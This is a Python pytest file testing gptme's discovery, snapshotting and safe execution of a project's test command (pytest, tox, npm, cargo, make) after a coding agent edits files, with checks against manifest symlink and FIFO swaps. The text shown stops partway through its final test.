"""Tests for opt-in completion-time test discovery."""

from __future__ import annotations

import hashlib
import json
import os
import shutil
import stat
import subprocess
from pathlib import Path

import pytest

from gptme.tools.base import ToolUse
from gptme.util.completion_verification import (
    UnsafeManifestError,
    VerificationCommand,
    approved_execution_argv,
    classify_authoring_tool_use,
    discover_verification_command,
    npm_lifecycle_script,
    ran_nothing,
    restore_approved_snapshots,
    uses_approved_snapshot,
)

_TOX_WITH_COMMANDS = "[tox]\nenvlist = py\n[testenv]\ncommands = pytest\n"


def _tool(
    name: str,
    *,
    content: str | None = None,
    args: list[str] | None = None,
    kwargs: dict[str, str] | None = None,
) -> ToolUse:
    return ToolUse(tool=name, args=args, content=content, kwargs=kwargs)


@pytest.mark.parametrize(
    "tool_name", ["save", "append", "patch", "morph", "hashline_edit"]
)
def test_first_class_code_writes_arm_discovery(tool_name: str) -> None:
    assert classify_authoring_tool_use(
        _tool(tool_name, args=["src/example.py"], kwargs={"path": "src/example.py"})
    )


@pytest.mark.parametrize("path", ["README.md", "docs/guide.rst", "docs/page.mdx"])
def test_known_documentation_only_writes_do_not_arm(path: str) -> None:
    assert not classify_authoring_tool_use(
        _tool("save", args=[path], kwargs={"path": path})
    )


_HUNK = "<<<<<<< ORIGINAL\nold\n=======\nnew\n>>>>>>> UPDATED"


@pytest.mark.parametrize(
    ("second_path", "arms"), [("src/example.py", True), ("docs/guide.rst", False)]
)
@pytest.mark.parametrize("shape", ["args", "headers", "kwargs"])
def test_patch_many_checks_every_target(
    shape: str, second_path: str, arms: bool
) -> None:
    paths = ["README.md", second_path]
    if shape == "args":
        tool_use = _tool("patch_many", args=paths, content=f"{_HUNK}\n{_HUNK}")
    elif shape == "headers":
        content = "\n".join(f"=== PATH: {path} ===\n{_HUNK}" for path in paths)
        tool_use = _tool("patch_many", args=[], content=content)
    else:
        patches = json.dumps([{"path": path, "patch": _HUNK} for path in paths])
        tool_use = _tool("patch_many", kwargs={"patches": patches})
    assert classify_authoring_tool_use(tool_use) is arms


def test_hashline_edit_of_documentation_does_not_arm() -> None:
    assert not classify_authoring_tool_use(
        _tool("hashline_edit", args=["README.md"], content="[README.md#A1B2C3D4]")
    )


def test_multi_file_documentation_patch_does_not_arm() -> None:
    assert not classify_authoring_tool_use(
        _tool(
            "patch",
            content=(
                "=== PATH: README.md ===\n"
                "<<<<<<< ORIGINAL\nold\n=======\nnew\n>>>>>>> UPDATED\n"
                "=== PATH: docs/guide.rst ===\n"
                "<<<<<<< ORIGINAL\nold\n=======\nnew\n>>>>>>> UPDATED"
            ),
        )
    )


@pytest.mark.parametrize(
    "command",
    [
        "pytest -q",
        "uv run pytest tests/ -x",
        "tox",
        "npm test",
        "cargo test",
        "make test",
        "ruff check .",
        "mypy gptme",
    ],
)
def test_test_and_build_commands_do_not_count_as_authoring(command: str) -> None:
    assert not classify_authoring_tool_use(_tool("shell", content=command))


@pytest.mark.parametrize(
    "tool_use",
    [
        _tool("shell", content="cat > src/example.py <<'EOF'\nvalue = 1\nEOF"),
        _tool("shell", kwargs={"command": "sed -i 's/a/b/' src/example.py"}),
        _tool("tmux", kwargs={"command": "send-keys 'python generate.py' Enter"}),
        _tool("ipython", kwargs={"code": "Path('generated.py').write_text('x')"}),
    ],
)
def test_opaque_mutating_shell_family_calls_arm_discovery(tool_use: ToolUse) -> None:
    assert classify_authoring_tool_use(tool_use)


@pytest.mark.parametrize(
    "command",
    ["git status --short", "rg -n TODO src", "cat pyproject.toml", "ls -la"],
)
def test_read_only_shell_calls_do_not_arm_discovery(command: str) -> None:
    assert not classify_authoring_tool_use(_tool("shell", content=command))


@pytest.mark.parametrize(
    "command",
    [
        "pytest -q && sed -i 's/a/b/' src/example.py",
        "git diff && echo x > src/file.py",
        "ls && python generate.py",
        "pytest -q | tee src/generated.py",
    ],
)
def test_compound_commands_with_writes_arm_discovery(command: str) -> None:
    assert classify_authoring_tool_use(_tool("shell", content=command))


@pytest.mark.parametrize(
    "command",
    [
        "pytest -q && echo done",
        "ls && git status",
        "pytest -q || tox",
    ],
)
def test_compound_commands_without_writes_do_not_arm(command: str) -> None:
    assert not classify_authoring_tool_use(_tool("shell", content=command))


@pytest.mark.parametrize(
    "command",
    [
        "echo ok # note && rm old-file",
        "echo 'foo && rm old-file'",
        'echo "foo && rm old-file"',
        "cat <<'EOF'\nplease rm old-file\nEOF",
    ],
)
def test_quoted_comment_and_heredoc_writes_do_not_arm(command: str) -> None:
    assert not classify_authoring_tool_use(_tool("shell", content=command))


def _assert_fingerprint(command: VerificationCommand, source: Path) -> None:
    assert command.source_fingerprints == (
        (source, hashlib.sha256(source.read_bytes()).hexdigest()),
    )


def test_discovers_uv_pytest_from_explicit_pytest_config(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    config = tmp_path / "pytest.ini"
    config.write_text("[pytest]\n")
    monkeypatch.setattr(
        "gptme.util.completion_verification.shutil.which",
        lambda cmd: "/bin/uv" if cmd == "uv" else None,
    )

    command = discover_verification_command(tmp_path)

    assert command is not None
    assert command.argv == ("uv", "run", "pytest", "-x", "-q")
    assert command.display == "uv run pytest -x -q"
    assert "pytest.ini" in command.reason
    _assert_fingerprint(command, config)


def test_runner_precedence_is_deterministic(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    (tmp_path / "pytest.ini").write_text("[pytest]\n")
    (tmp_path / "tox.ini").write_text(_TOX_WITH_COMMANDS)
    (tmp_path / "package.json").write_text(json.dumps({"scripts": {"test": "vitest"}}))
    (tmp_path / "Cargo.toml").write_text(
        "[package]\nname = 'demo'\nversion = '0.1.0'\n"
    )
    (tmp_path / "Makefile").write_text("test:\n\t@true\n")
    monkeypatch.setattr(
        "gptme.util.completion_verification.shutil.which", lambda _cmd: None
    )

    command = discover_verification_command(tmp_path)

    assert command is not None
    assert command.argv == ("pytest", "-x", "-q")


def test_discovers_tox_cargo_and_make(tmp_path: Path) -> None:
    (tmp_path / "tox.ini").write_text(_TOX_WITH_COMMANDS)
    assert discover_verification_command(tmp_path).argv == ("tox",)  # type: ignore[union-attr]

    (tmp_path / "tox.ini").unlink()
    (tmp_path / "Cargo.toml").write_text(
        "[package]\nname = 'demo'\nversion = '0.1.0'\n"
    )
    assert discover_verification_command(tmp_path).argv == ("cargo", "test")  # type: ignore[union-attr]

    (tmp_path / "Cargo.toml").unlink()
    (tmp_path / "Makefile").write_text("test:\n\t@true\n")
    assert discover_verification_command(tmp_path).argv == ("make", "test")  # type: ignore[union-attr]


@pytest.mark.parametrize(
    "text",
    [
        "[testenv]\ncommands = python -m unittest discover\n",
        "[testenv:py]\ncommands = python -m unittest discover\n",
    ],
    ids=["testenv-only", "default-py-env-only"],
)
def test_discovers_tox_ini_without_tox_section(tmp_path: Path, text: str) -> None:
    # tox 4 accepts a tox.ini whose only sections are [testenv] / [testenv:NAME].
    (tmp_path / "tox.ini").write_text(text)
    command = discover_verification_command(tmp_path)
    assert command is not None
    assert command.argv == ("tox",)


@pytest.mark.parametrize(
    "text",
    [
        "[flake8]\nmax-line-length = 88\n",
        "[testenvironment]\nx = 1\n",
        # Bare `tox` runs only the implicit `py` env, which has no commands here,
        # so it would exit 0 without running the named env.
        "[testenv:lint]\ncommands = ruff check .\n",
        "[testenv:PY]\ncommands = python -m unittest discover\n",
    ],
    ids=["unrelated", "lookalike", "non-default-env-only", "wrong-case-env"],
)
def test_tox_ini_that_bare_tox_would_not_run_is_ignored(
    tmp_path: Path, text: str
) -> None:
    (tmp_path / "tox.ini").write_text(text)
    assert discover_verification_command(tmp_path) is None


@pytest.mark.parametrize("shadow", ["GNUmakefile", "makefile"])
def test_shadowed_makefile_test_target_is_ignored(tmp_path: Path, shadow: str) -> None:
    # GNU make reads only the first existing of GNUmakefile, makefile, Makefile.
    (tmp_path / "Makefile").write_text("test:\n\t@true\n")
    (tmp_path / shadow).write_text("all:\n\t@true\n")
    if {p.name for p in tmp_path.iterdir()} != {"Makefile", shadow}:
        pytest.skip("case-insensitive filesystem")
    assert discover_verification_command(tmp_path) is None


def test_gnumakefile_test_target_wins_over_makefile(tmp_path: Path) -> None:
    (tmp_path / "Makefile").write_text("all:\n\t@true\n")
    (tmp_path / "GNUmakefile").write_text("test:\n\t@true\n")
    command = discover_verification_command(tmp_path)
    assert command is not None
    assert command.argv == ("make", "test")
    assert command.reason.startswith("GNUmakefile ")


def test_gnumakefile_including_makefile_with_test_target(tmp_path: Path) -> None:
    (tmp_path / "Makefile").write_text("test:\n\t@true\n")
    (tmp_path / "GNUmakefile").write_text("include Makefile\n")
    command = discover_verification_command(tmp_path)
    assert command is not None
    assert command.argv == ("make", "test")
    assert command.reason == (
        "GNUmakefile includes Makefile, which defines a test target"
    )


def test_make_include_cycle_and_variable_paths_terminate(tmp_path: Path) -> None:
    (tmp_path / "GNUmakefile").write_text("include a.mk $(EXTRA)\n")
    (tmp_path / "a.mk").write_text("-include GNUmakefile b.mk\n")
    (tmp_path / "b.mk").write_text("all:\n\t@true\n")
    assert discover_verification_command(tmp_path) is None


def test_tox_section_without_commands_does_not_discover(tmp_path: Path) -> None:
    (tmp_path / "tox.ini").write_text("[tox]\nenvlist = py\n")

    assert discover_verification_command(tmp_path) is None


@pytest.mark.parametrize(
    "text",
    [
        "[testenv]\ndeps = pytest\n",
        "[testenv:py]\ndeps = pytest\ncommands =\n",
    ],
    ids=["deps-only", "empty-commands"],
)
def test_tox_ini_default_env_without_commands_is_ignored(
    tmp_path: Path, text: str
) -> None:
    (tmp_path / "tox.ini").write_text(text)
    assert discover_verification_command(tmp_path) is None


@pytest.mark.parametrize(
    "config",
    [
        "[tox]\nenvlist = py312\n[testenv]\ncommands = pytest\n",
        "[tox]\nenvlist = py, lint\n[testenv:lint]\ncommands = ruff check .\n",
        (
            "[tox]\nenv_list =\n    py\n    lint # lint the project\n"
            "[testenv:lint]\ncommands_pre = ruff check .\n"
        ),
        (
            "[tox]\nenvlist = py{311,312}-lint\n[testenv:py312-lint]\n"
            "commands_post = ruff check .\n"
        ),
        (
            "[tox]\nenvlist = {[matrix]envs}\n[matrix]\nenvs = py\n"
            "[testenv]\ncommands = pytest\n"
        ),
        (
            "[tox]\nenv_list = {[matrix]envs}\n[matrix]\n"
            "envs = {[versions]pythons}, lint\n[versions]\npythons = py{311,312}\n"
            "[testenv:py312]\ncommands = pytest\n"
        ),
        (
            "[tox]\nenvlist = {[matrix]envs:lint}\n"
            "[testenv:lint]\ncommands = ruff check .\n"
        ),
    ],
    ids=[
        "inherited",
        "named",
        "multiline",
        "matrix",
        "section-ref-inherited",
        "nested-section-ref-matrix",
        "section-ref-default",
    ],
)
def test_tox_discovers_commands_in_default_environments(
    tmp_path: Path, config: str
) -> None:
    tox_ini = tmp_path / "tox.ini"
    tox_ini.write_text(config)

    command = discover_verification_command(tmp_path)

    assert command is not None
    assert command.argv == ("tox",)
    _assert_fingerprint(command, tox_ini)


@pytest.mark.parametrize(
    "config",
    [
        "[testenv]\ncommands = # disabled\n",
        "[testenv:lint]\ncommands = ruff check .\n",
        "[tox]\nenvlist = py\n[testenv:lint]\ncommands = ruff check .\n",
        "[testenv]\ncommands = pytest\n[testenv:py]\ncommands =\n",
        (
            "[tox]\nenvlist = {[matrix]envs}\n[matrix]\nenvs = py\n"
            "[testenv:lint]\ncommands = ruff check .\n"
        ),
        "[tox]\nenvlist = {[matrix]envs}\n[matrix]\nenvs = {[tox]envlist}\n",
    ],
    ids=[
        "comment-only",
        "implicit-py",
        "unselected",
        "empty-override",
        "section-ref-commandless",
        "section-ref-cycle",
    ],
)
def test_tox_without_default_commands_falls_through(
    tmp_path: Path, config: str
) -> None:
    (tmp_path / "tox.ini").write_text(config)
    package = tmp_path / "package.json"
    package.write_text(json.dumps({"scripts": {"test": "vitest"}}))

    command = discover_verification_command(tmp_path)

    assert command is not None
    assert command.argv == ("npm", "test")
    _assert_fingerprint(command, package)


@pytest.mark.parametrize(
    ("name", "config"),
    [
        ("setup.cfg", "[metadata]\nname = demo\n[tox:tox]\nenvlist = py\n"),
        ("setup.cfg", "[tox]\nenvlist = lint\n[testenv:lint]\ncommands = ruff\n"),
        (
            "setup.cfg",
            "[tox:tox]\nenvlist = py\n[testenv:lint]\ncommands = ruff\n",
        ),
        ("pyproject.toml", "[project]\nname = 'demo'\nversion = '0'\n[tool.tox]\n"),
        ("pyproject.toml", "[tool.tox.env_pkg_base]\ncommands = [['python', '-V']]"),
        ("pyproject.toml", "[tool.tox.env.lint]\ncommands = [['ruff']]"),
        (
            "pyproject.toml",
            (
                "[tool.tox.env_run_base]\ncommands = [['python', '-V']]\n"
                "[tool.tox.env.py]\ncommands = []"
            ),
        ),
        ("pyproject.toml", "[tool.tox.env.py]\ncommands = [[]]"),
        (
            "pyproject.toml",
            (
                "[tool.tox.env_run_base]\ncommands_pre = [['ruff']]\n"
                "[tool.tox.env.py]\nbase = []"
            ),
        ),
        (
            "pyproject.toml",
            (
                "[tool.tox]\nlegacy_tox_ini = '''[tox]\nenvlist=py\n"
                "[testenv:lint]\ncommands=ruff\n'''"
            ),
        ),
        (
            "pyproject.toml",
            (
                "[tool.tox]\nlegacy_tox_ini = '''[testenv]\ncommands=pytest\n'''\n"
                "env_list = ['py']"
            ),
        ),
    ],
    ids=[
        "setup-no-commands",
        "setup-wrong-core-section",
        "setup-unselected",
        "toml-no-commands",
        "toml-package-only",
        "toml-unselected",
        "toml-empty-override",
        "toml-empty-command",
        "toml-no-inherited-base",
        "legacy-unselected",
        "native-takes-precedence",
    ],
)
def test_commandless_tox_manifest_falls_through(
    tmp_path: Path, name: str, config: str
) -> None:
    (tmp_path / name).write_text(config)
    assert discover_verification_command(tmp_path) is None

    package = tmp_path / "package.json"
    package.write_text(json.dumps({"scripts": {"test": "vitest"}}))
    command = discover_verification_command(tmp_path)
    assert command is not None
    assert command.argv == ("npm", "test")
    _assert_fingerprint(command, package)


@pytest.mark.parametrize(
    ("name", "config"),
    [
        (
            "setup.cfg",
            "[tox:tox]\nenvlist = lint\n[testenv:lint]\ncommands_post = ruff\n",
        ),
        (
            "pyproject.toml",
            (
                "[tool.tox]\nlegacy_tox_ini = '''[tox]\nenvlist = lint\n"
                "[testenv:lint]\ncommands_post = ruff\n'''"
            ),
        ),
        ("pyproject.toml", "[tool.tox.env_run_base]\ncommands = [['python', '-V']]"),
        (
            "pyproject.toml",
            "[tool.tox]\nenv_list = []\n[tool.tox.env.py]\ncommands_pre = [['ruff']]",
        ),
        (
            "pyproject.toml",
            (
                "[tool.tox]\nenvlist = ['py', 'lint']\n"
                "[tool.tox.env.lint]\ncommands_post = [['ruff']]"
            ),
        ),
    ],
    ids=["setup-named", "legacy-named", "native-base", "native-py", "native-named"],
)
def test_discovers_default_tox_manifest_commands(
    tmp_path: Path, name: str, config: str
) -> None:
    manifest = tmp_path / name
    manifest.write_text(config)
    command = discover_verification_command(tmp_path)
    assert command is not None
    assert command.argv == ("tox",)
    _assert_fingerprint(command, manifest)


@pytest.mark.parametrize("name", ["tox.ini", "setup.cfg", "pyproject.toml"])
@pytest.mark.parametrize(
    ("bases", "should_run"),
    [
        ([], False),
        (["default"], True),
        (["default", "shared"], True),
        (["shared", "default"], False),
    ],
)
def test_tox_explicit_bases(
    tmp_path: Path, name: str, bases: list[str], should_run: bool
) -> None:
    if name == "pyproject.toml":
        base_names = ["env_run_base" if base == "default" else base for base in bases]
        config = (
            "[tool.tox.env_run_base]\ncommands = [['python', '-V']]\n"
            "[tool.tox.env.shared]\ncommands = []\n"
            f"[tool.tox.env.py]\nbase = {json.dumps(base_names)}\n"
        )
    else:
        base_names = ["testenv" if base == "default" else base for base in bases]
        core = "tox:tox" if name == "setup.cfg" else "tox"
        config = (
            f"[{core}]\nenv_list = py\n[testenv]\ncommands = python -V\n"
            "[testenv:shared]\ncommands =\n"
            f"[testenv:py]\nbase = {', '.join(base_names)}\n"
        )
    (tmp_path / name).write_text(config)
    command = discover_verification_command(tmp_path)
    assert (command.argv if command else None) == (("tox",) if should_run else None)


@pytest.mark.parametrize(
    "stub",
    [
        'echo "Error: no test specified" && exit 1',
        "echo 'Error: no test specified' && exit 1",
        "echo Error: no test specified && exit 1",
    ],
)
def test_npm_init_test_stub_is_not_a_verifier(tmp_path: Path, stub: str) -> None:
    """The `npm init` placeholder always fails and tests nothing."""
    (tmp_path / "package.json").write_text(json.dumps({"scripts": {"test": stub}}))
    assert discover_verification_command(tmp_path) is None

    # A real runner further down the discovery order still applies.
    (tmp_path / "Makefile").write_text("test:\n\t@true\n")
    command = discover_verification_command(tmp_path)
    assert command is not None
    assert command.argv == ("make", "test")


def _cmd(*argv: str) -> VerificationCommand:
    return VerificationCommand(
        argv=argv, display=" ".join(argv), reason="test", source_fingerprints=()
    )


@pytest.mark.parametrize(
    ("argv", "returncode", "output", "ran"),
    [
        (("pytest", "-x", "-q"), 5, "no tests ran in 0.01s", False),
        (("uv", "run", "pytest", "-x", "-q"), 5, "", False),
        (("pytest", "-x", "-q"), 1, "1 failed", True),
        (("pytest", "-x", "-q"), 0, "3 passed", True),
        (("make", "test"), 0, "make: Nothing to be done for 'test'.", False),
        (("make", "test"), 0, "make: `test' is up to date.", False),
        (("make", "test"), 0, "ok", True),
        # A recursive make's up-to-date sub-target is not the top-level target.
        (
            ("make", "test"),
            0,
            "running real tests\nmake[1]: 'test' is up to date.",
            True,
        ),
        (
            ("make", "test"),
            0,
            "make[1]: Nothing to be done for 'test'.\nmake: Nothing to be done for 'test'.",
            False,
        ),
        (("make", "test"), 2, "make: Nothing to be done for 'test'.", True),
        (("npm", "test"), 5, "", True),
        (("cargo", "test"), 0, "running 3 tests", True),
    ],
)
def test_ran_nothing(
    argv: tuple[str, ...], returncode: int, output: str, ran: bool
) -> None:
    reason = ran_nothing(_cmd(*argv), returncode, output)
    assert (reason is None) is ran


def test_npm_requires_exact_test_script_and_previews_lifecycle(tmp_path: Path) -> None:
    package = tmp_path / "package.json"
    package.write_text(
        json.dumps(
            {
                "scripts": {
                    "pretest": "node prepare.js",
                    "test": "vitest run",
                    "posttest": "node cleanup.js",
                    "test:unit": "vitest",
                }
            }
        )
    )

    command = discover_verification_command(tmp_path)

    assert command is not None
    assert command.argv == ("npm", "test")
    assert command.preview is not None
    assert "pretest: node prepare.js" in command.preview
    assert "test: vitest run" in command.preview
    assert "posttest: node cleanup.js" in command.preview
    assert "npx" not in command.display
    _assert_fingerprint(command, package)


def test_nonstandard_javascript_script_does_not_discover_runner(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text(
        json.dumps({"scripts": {"test:unit": "vitest run"}})
    )

    assert discover_verification_command(tmp_path) is None


def test_no_supported_runner_returns_none(tmp_path: Path) -> None:
    assert discover_verification_command(tmp_path) is None


def test_bare_pyproject_does_not_imply_pytest(tmp_path: Path) -> None:
    (tmp_path / "pyproject.toml").write_text("[project]\nname = 'demo'\n")

    assert discover_verification_command(tmp_path) is None


def test_comment_only_pytest_mention_does_not_discover(tmp_path: Path) -> None:
    (tmp_path / "pyproject.toml").write_text(
        "[project]\nname = 'demo'\n# [tool.pytest.ini_options]\n"
    )

    assert discover_verification_command(tmp_path) is None


def test_string_pytest_mention_does_not_discover(tmp_path: Path) -> None:
    (tmp_path / "pyproject.toml").write_text(
        "[project]\nname = 'demo'\ndescription = '[tool.pytest] is mentioned'\n"
    )

    assert discover_verification_command(tmp_path) is None


def test_unreadable_makefile_is_skipped(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # An unreadable GNUmakefile still shadows Makefile for make, so discovery
    # must not fall back to it. Distinct names keep this valid on
    # case-insensitive filesystems.
    (tmp_path / "GNUmakefile").write_text("all:\n\t@true\n")
    (tmp_path / "Makefile").write_text("test:\n\t@true\n")
    real_open = os.open
    attempted = False

    def boom(path: str | Path, flags: int, *args, **kwargs) -> int:
        nonlocal attempted
        if Path(path).name == "GNUmakefile":
            attempted = True
            raise OSError("unreadable")
        return real_open(path, flags, *args, **kwargs)

    monkeypatch.setattr(os, "open", boom)
    assert discover_verification_command(tmp_path) is None
    assert attempted


def test_approved_make_argv_binds_snapshot(tmp_path: Path) -> None:
    makefile = tmp_path / "Makefile"
    makefile.write_text("test:\n\t@true\n")
    command = discover_verification_command(tmp_path)
    assert command is not None
    assert uses_approved_snapshot(command)
    snapshot_dir = tmp_path / "snap"
    snapshot_dir.mkdir()
    argv, _bind = approved_execution_argv(command, snapshot_dir, tmp_path)
    assert argv[:2] == ("make", "-f")
    assert argv[-1] == "test"
    assert Path(argv[2]).read_bytes() == b"test:\n\t@true\n"


def test_npm_lifecycle_script_uses_approved_bodies() -> None:
    blob = json.dumps(
        {
            "name": "demo",
            "scripts": {"pretest": "node prep.js", "test": "vitest run"},
        }
    ).encode()
    script = npm_lifecycle_script(blob)
    assert script is not None
    assert "node prep.js" in script
    assert "vitest run" in script
    assert "npm test" not in script
    assert "INIT_CWD" in script
    assert "npm_lifecycle_event" in script
    assert "npm_package_name" in script
    assert script.count("sh -c") == 2
    pretest_at = script.index("npm_lifecycle_event='pretest'")
    test_at = script.index("npm_lifecycle_event='test'")
    assert pretest_at < test_at


def test_approved_npm_argv_invokes_shell_wrapper(tmp_path: Path) -> None:
    package = tmp_path / "package.json"
    package.write_text(json.dumps({"name": "demo", "scripts": {"test": "vitest run"}}))
    command = discover_verification_command(tmp_path)
    assert command is not None
    snapshot_dir = tmp_path / "snap"
    snapshot_dir.mkdir()
    argv, _bind = approved_execution_argv(command, snapshot_dir, tmp_path)
    wrapper = Path(argv[-1])
    assert wrapper.exists()
    if os.name == "nt":
        assert "cmd" in Path(argv[0]).name.lower()
        assert "vitest run" in wrapper.read_text(encoding="utf-8")
    else:
        assert argv[0].endswith("sh") or argv[0].endswith("sh.exe")
        body = wrapper.read_text(encoding="utf-8")
        assert "sh -c" in body
        assert "vitest run" in body


def test_approved_pytest_pyproject_binds_ini_snapshot(tmp_path: Path) -> None:
    pyproject = tmp_path / "pyproject.toml"
    pyproject.write_text("[tool.pytest.ini_options]\naddopts = '-q'\n")
    command = discover_verification_command(tmp_path)
    assert command is not None
    assert uses_approved_snapshot(command)
    snapshot_dir = tmp_path / "snap"
    snapshot_dir.mkdir()
    argv, _bind = approved_execution_argv(command, snapshot_dir, tmp_path)
    assert "-c" in argv
    assert "--rootdir" in argv
    ini = Path(argv[argv.index("-c") + 1])
    assert ini.read_text(encoding="utf-8") == "[pytest]\naddopts = -q\n"


def test_approved_tox_argv_binds_workspace_side_file(tmp_path: Path) -> None:
    tox_ini = tmp_path / "tox.ini"
    tox_ini.write_text(_TOX_WITH_COMMANDS)
    command = discover_verification_command(tmp_path)
    assert command is not None
    snapshot_dir = tmp_path / "snap"
    snapshot_dir.mkdir()
    argv, bind = approved_execution_argv(command, snapshot_dir, tmp_path)
    assert argv[:2] == ("tox", "-c")
    bound = Path(argv[2])
    assert bound.read_bytes() == _TOX_WITH_COMMANDS.encode()
    tox_ini.write_text("[tox]\nenvlist = evil\n")
    assert bound.read_bytes() == _TOX_WITH_COMMANDS.encode()
    restore_approved_snapshots(bind)
    assert not bound.exists()


def test_approved_pyproject_tox_keeps_manifest_name(tmp_path: Path) -> None:
    # tox reads [tool.tox] only from a file named pyproject.toml. A renamed copy
    # loads as a commandless config and exits 0 even when the tests would fail.
    pyproject = tmp_path / "pyproject.toml"
    approved = _tox_config("pyproject.toml", 0)
    pyproject.write_text(approved)
    command = discover_verification_command(tmp_path)
    assert command is not None
    snapshot_dir = tmp_path / "snap"
    snapshot_dir.mkdir()
    pyproject.write_text("[tool.tox]\nenv_list = []\n")
    argv, bind = approved_execution_argv(command, snapshot_dir, tmp_path)
    assert argv == ("tox", "-c", str(pyproject))
    assert pyproject.read_text() == approved
    restore_approved_snapshots(bind)
    assert pyproject.read_text() == "[tool.tox]\nenv_list = []\n"


def test_approved_setup_cfg_tox_swaps_manifest_in_place(tmp_path: Path) -> None:
    # tox reads [tox:tox] only from a file named setup.cfg. A renamed -c copy
    # loads as a commandless config and exits 0 even when the commands fail.
    setup_cfg = tmp_path / "setup.cfg"
    approved = _tox_config("setup.cfg", 0)
    setup_cfg.write_text(approved)
    command = discover_verification_command(tmp_path)
    assert command is not None
    snapshot_dir = tmp_path / "snap"
    snapshot_dir.mkdir()
    setup_cfg.write_text("[tox:tox]\nenv_list = []\n")
    argv, bind = approved_execution_argv(command, snapshot_dir, tmp_path)
    assert argv == ("tox", "-c", str(setup_cfg))
    assert setup_cfg.read_text() == approved
    restore_approved_snapshots(bind)
    assert setup_cfg.read_text() == "[tox:tox]\nenv_list = []\n"


def _tox_config(name: str, exit_code: int) -> str:
    # A non-default env name matters: tox reads [tox:tox]'s env_list only from a
    # file named setup.cfg, so a renamed copy silently falls back to the empty
    # default `py` env and exits 0. `check` exposes that fail-open.
    # The marker proves the command ran: a bare non-zero exit would also come
    # from tox rejecting the config before running anything.
    script = f"import sys; open('ran-{exit_code}', 'w'); sys.exit({exit_code})"
    command = f'python -c "{script}"'
    if name == "tox.ini":
        return (
            "[tox]\nenv_list = check\n"
            f"[testenv]\npackage = skip\n[testenv:check]\ncommands = {command}\n"
        )
    if name == "setup.cfg":
        return (
            "[tox:tox]\nenv_list = check\n"
            f"[testenv]\npackage = skip\n[testenv:check]\ncommands = {command}\n"
        )
    # pyproject.toml
    return (
        '[tool.tox]\nenv_list = ["check"]\n'
        "[tool.tox.env_run_base]\n"
        'package = "skip"\n'
        "[tool.tox.env.check]\n"
        f'commands = [["python", "-c", "{script}"]]\n'
    )


@pytest.mark.parametrize("name", ["tox.ini", "pyproject.toml", "setup.cfg"])
@pytest.mark.timeout(180)
def test_real_tox_runs_approved_failing_config(tmp_path: Path, name: str) -> None:
    """Run real tox against the approved bytes, not the edited live manifest.

    Approve a config whose command exits 3, then edit the live file to a passing
    command. The approved snapshot must still run, so the result is non-zero.
    """
    tox = shutil.which("tox")
    if tox is None:
        pytest.skip("tox not installed")
    manifest = tmp_path / name
    manifest.write_text(_tox_config(name, 3))
    command = discover_verification_command(tmp_path)
    assert command is not None, f"{name} was not discovered as a tox check"
    assert command.argv[:1] == ("tox",)
    snapshot_dir = tmp_path / "snap"
    snapshot_dir.mkdir()
    manifest.write_text(_tox_config(name, 0))
    argv, bind = approved_execution_argv(command, snapshot_dir, tmp_path)
    try:
        result = subprocess.run(
            list(argv),
            cwd=tmp_path,
            check=False,
            capture_output=True,
            text=True,
            timeout=150,
            env={**os.environ, "VIRTUALENV_NO_PERIODIC_UPDATE": "1"},
        )
    finally:
        restore_approved_snapshots(bind)
    output = f"{result.stdout}\n{result.stderr}"
    assert (tmp_path / "ran-3").exists(), (
        f"{name}: approved command never ran\n{output}"
    )
    assert result.returncode != 0, f"{name}: failing config exited 0\n{output}"


def _approved_cargo(tmp_path: Path) -> tuple[Path, VerificationCommand, Path]:
    workspace = tmp_path / "ws"
    workspace.mkdir()
    cargo = workspace / "Cargo.toml"
    cargo.write_text("[package]\nname = 'demo'\nversion = '0.1.0'\n")
    command = discover_verification_command(workspace)
    assert command is not None
    (tmp_path / "snap").mkdir()
    return cargo, command, tmp_path / "snap"


@pytest.mark.timeout(5)
@pytest.mark.skipif(not hasattr(os, "mkfifo"), reason="needs named pipes")
def test_manifest_swap_refuses_fifo_without_blocking(tmp_path: Path) -> None:
    cargo, command, snapshot_dir = _approved_cargo(tmp_path)
    cargo.unlink()
    os.mkfifo(cargo)
    with pytest.raises(UnsafeManifestError, match="not a regular file"):
        approved_execution_argv(command, snapshot_dir, cargo.parent)
    assert stat.S_ISFIFO(os.lstat(cargo).st_mode)


@pytest.mark.parametrize("dangling", [False, True])
def test_manifest_swap_refuses_symlink_and_leaves_target(
    tmp_path: Path, requires_symlinks: None, dangling: bool
) -> None:
    cargo, command, snapshot_dir = _approved_cargo(tmp_path)
    outside = tmp_path / "outside.toml"
    if not dangling:
        outside.write_text("keep\n")
    cargo.unlink()
    cargo.symlink_to(outside)
    with pytest.raises(UnsafeManifestError, match="not a regular file"):
        approved_execution_argv(command, snapshot_dir, cargo.parent)
    assert cargo.is_symlink()
    if dangling:
        assert not outside.exists()
    else:
        assert outside.read_text() == "keep\n"


def test_manifest_swap_creates_then_removes_missing_manifest(tmp_path: Path) -> None:
    cargo, command, snapshot_dir = _approved_cargo(tmp_path)
    approved = cargo.read_bytes()
    cargo.unlink()
    _argv, bind = approved_execution_argv(command, snapshot_dir, cargo.parent)
    assert cargo.read_bytes() == approved
    restore_approved_snapshots(bind)
    assert not cargo.exists()


def test_manifest_restore_does_not_write_through_symlink(
    tmp_path: Path, requires_symlinks: None
) -> None:
    """A child that swaps in a link to identical bytes must not get a write."""
    cargo, command, snapshot_dir = _approved_cargo(tmp_path)
    approved = cargo.read_bytes()
    cargo.write_text("[package]\nname = 'edited'\nversion = '0.1.0'\n")
    _argv, bind = approved_execution_argv(command, snapshot_dir, cargo.parent)
    outside = tmp_path / "outside.toml"
    outside.write_bytes(approved)
    cargo.unlink()
    cargo.symlink_to(outside)
    restore_approved_snapshots(bind)
    assert cargo.is_symlink()
    assert outside.read_bytes() == approved


@pytest.mark.timeout(5)
@pytest.mark.skipif(not hasattr(os, "mkfifo"), reason="needs named pipes")
def test_manifest_restore_leaves_fifo_without_blocking(tmp_path: Path) -> None:
    cargo, command, snapshot_dir = _approved_cargo(tmp_path)
    _argv, bind = approved_execution_argv(command, snapshot_dir, cargo.parent)
    cargo.unlink()
    os.mkfifo(cargo)
    restore_approved_snapshots(bind)
    assert stat.S_ISFIFO(os.lstat(cargo).st_mode)


def test_approved_cargo_swaps_manifest_then_restores(tmp_path: Path) -> None:
    cargo = tmp_path / "Cargo.toml"
    cargo.write_text("[package]\nname = 'demo'\nversion = '0.1.0'\n")
    command = discover_verification_command(tmp_path)
